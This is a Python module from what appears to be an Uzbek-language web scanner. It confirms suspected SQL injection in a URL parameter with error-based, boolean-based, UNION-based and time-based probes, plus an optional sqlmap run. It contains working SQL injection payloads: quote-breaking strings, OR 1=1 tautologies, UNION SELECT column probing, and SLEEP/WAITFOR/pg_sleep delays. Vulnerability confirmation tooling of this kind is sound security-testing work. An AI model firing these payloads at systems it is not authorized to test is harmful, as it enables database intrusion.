"""SQLi ko'p-texnikali tasdiqlash (confirmation).

ML model (Model 2) zaiflikка shubha qilgач, bu modul uni TO'RTTA mustaqil, deterministik
texnika bilan qayta tekshiradi. Kamida bittasi tasdiqlasa — zaiflik "TASDIQLANGAN" deyiladi.
Bu heuristik ML bashoratини aniq dalil bilan mustahkamlaydi va noto'g'ri ishoratни kamaytiradi.

Texnikalar:
  • error-based   — buzuq so'rov SQL xato matnini chiqaradimi
  • boolean-based — rost-shart va yolg'on-shart javoblari izchil farq qiladimi
  • union-based   — UNION SELECT orqali yuborilgan marker javobда aks etadimi
  • time-based    — shartli SLEEP/pg_sleep/WAITFOR javobni sekinlashtiradimi

Hech qanday ma'lumot o'zgartirmaydi/o'chirmaydi — faqat o'qiydi va solishtiradi.
"""
from difflib import SequenceMatcher

from .features import SQL_ERROR_RE

MARKER = "UQ7M4RKZ"


def _sim(a, b):
    return SequenceMatcher(None, a[:4000], b[:4000]).ratio()


def _get(tgt, url, param, value):
    from .dynamic_scanner import _set_param
    try:
        r, dt = tgt.get(_set_param(url, param, value))
        return r.text, r.status_code, dt
    except Exception:  # noqa: BLE001
        return "", 0, 0.0


# --- 1) error-based ---
def check_error(tgt, url, param, base_body):
    for payload in ["1'", "1\"", "1')", "1'%", "1' OR '"]:
        body, status, _ = _get(tgt, url, param, payload)
        if SQL_ERROR_RE.search(body) and not SQL_ERROR_RE.search(base_body):
            sig = SQL_ERROR_RE.search(body)
            return True, f"'{payload}' -> SQL xato: {sig.group(0)[:40]}"
    return False, ""


# --- 2) boolean-based ---
def check_boolean(tgt, url, param, base_body):
    pairs = [
        ("1' OR '1'='1' -- ", "1' AND '1'='2' -- "),
        ("1%' OR '1'='1' -- ", "1%' AND '1'='2' -- "),
        ("1' OR 1=1 -- ", "1' AND 1=2 -- "),
    ]
    for ptrue, pfalse in pairs:
        tb, ts, _ = _get(tgt, url, param, ptrue)
        fb, fs, _ = _get(tgt, url, param, pfalse)
        if ts != 200 or fs != 200 or not tb or not fb:
            continue
        # rost va yolg'on javoblari sezilarli farq qilsa va yolg'on ~ bazaviyga o'xshasa
        if _sim(tb, fb) < 0.9 and _sim(fb, base_body) > _sim(tb, base_body):
            return True, f"rost('{ptrue.strip()}') ≠ yolg'on('{pfalse.strip()}'), o'xshashlik={_sim(tb, fb):.2f}"
    return False, ""


# --- 3) union-based ---
def check_union(tgt, url, param, base_body):
    for ncols in range(1, 9):
        cols = ",".join([f"'{MARKER}'" if i == 0 else "NULL" for i in range(ncols)])
        for pref in ["nonexistent' UNION SELECT ", "-1 UNION SELECT ", "nonexistent%' UNION SELECT "]:
            body, status, _ = _get(tgt, url, param, f"{pref}{cols} -- ")
            if MARKER in body and MARKER not in base_body:
                return True, f"{ncols} ustun -> marker aks etdi (UNION SELECT)"
    return False, ""


# --- 4) time-based ---
def check_time(tgt, url, param, base_time, threshold=2.5):
    payloads = [
        "1' OR SLEEP(3) -- ",           # MySQL
        "1'; WAITFOR DELAY '0:0:3' -- ",  # MSSQL
        "1' OR pg_sleep(3) -- ",         # PostgreSQL
        "1' OR 1=(SELECT 1 FROM pg_sleep(3)) -- ",
    ]
    for p in payloads:
        _, status, dt = _get(tgt, url, param, p)
        if dt >= max(threshold, base_time + 2.0):
            return True, f"'{p.strip()}' -> javob {dt:.1f}s kechikdi (time-based blind)"
    return False, ""


def check_sqlmap(url, param, timeout=150):
    """Tashqi vosita sqlmap bilan tasdiqlash (ixtiyoriy). sqlmap o'rnatilgan bo'lishi kerak."""
    import shutil
    import subprocess
    from .dynamic_scanner import _set_param
    if not shutil.which("sqlmap"):
        return False, "sqlmap o'rnatilmagan"
    target = _set_param(url, param, "1")
    try:
        out = subprocess.run(
            ["sqlmap", "-u", target, "-p", param, "--batch", "--level=1", "--risk=1",
             "--technique=BEU", "--timeout=8", "--retries=0", "-v0", "--flush-session"],
            capture_output=True, text=True, timeout=timeout).stdout
    except (subprocess.SubprocessError, OSError) as e:
        return False, f"sqlmap xatosi: {e}"
    if "is vulnerable" in out or f"Parameter: {param}" in out:
        dbms = ""
        for line in out.splitlines():
            if "back-end DBMS" in line:
                dbms = line.split(":")[-1].strip()
        return True, f"sqlmap: '{param}' zaif" + (f", DBMS: {dbms}" if dbms else "")
    return False, "sqlmap zaiflik topmadi"


def verify_sqli(tgt, url, param, do_time=True, use_sqlmap=False):
    """Natija: {confirmed, techniques:[(nom, dalil)], count}."""
    from .dynamic_scanner import BENIGN
    base_body, _, base_time = _get(tgt, url, param, BENIGN)
    techniques = []
    for name, fn in [("error-based", lambda: check_error(tgt, url, param, base_body)),
                     ("boolean-based", lambda: check_boolean(tgt, url, param, base_body)),
                     ("union-based", lambda: check_union(tgt, url, param, base_body))]:
        try:
            ok, detail = fn()
            if ok:
                techniques.append((name, detail))
        except Exception:  # noqa: BLE001
            pass
    if do_time:
        try:
            ok, detail = check_time(tgt, url, param, base_time)
            if ok:
                techniques.append(("time-based", detail))
        except Exception:  # noqa: BLE001
            pass
    if use_sqlmap:
        try:
            ok, detail = check_sqlmap(url, param)
            if ok:
                techniques.append(("sqlmap (tashqi vosita)", detail))
        except Exception:  # noqa: BLE001
            pass
    return {"confirmed": len(techniques) > 0, "techniques": techniques, "count": len(techniques)}
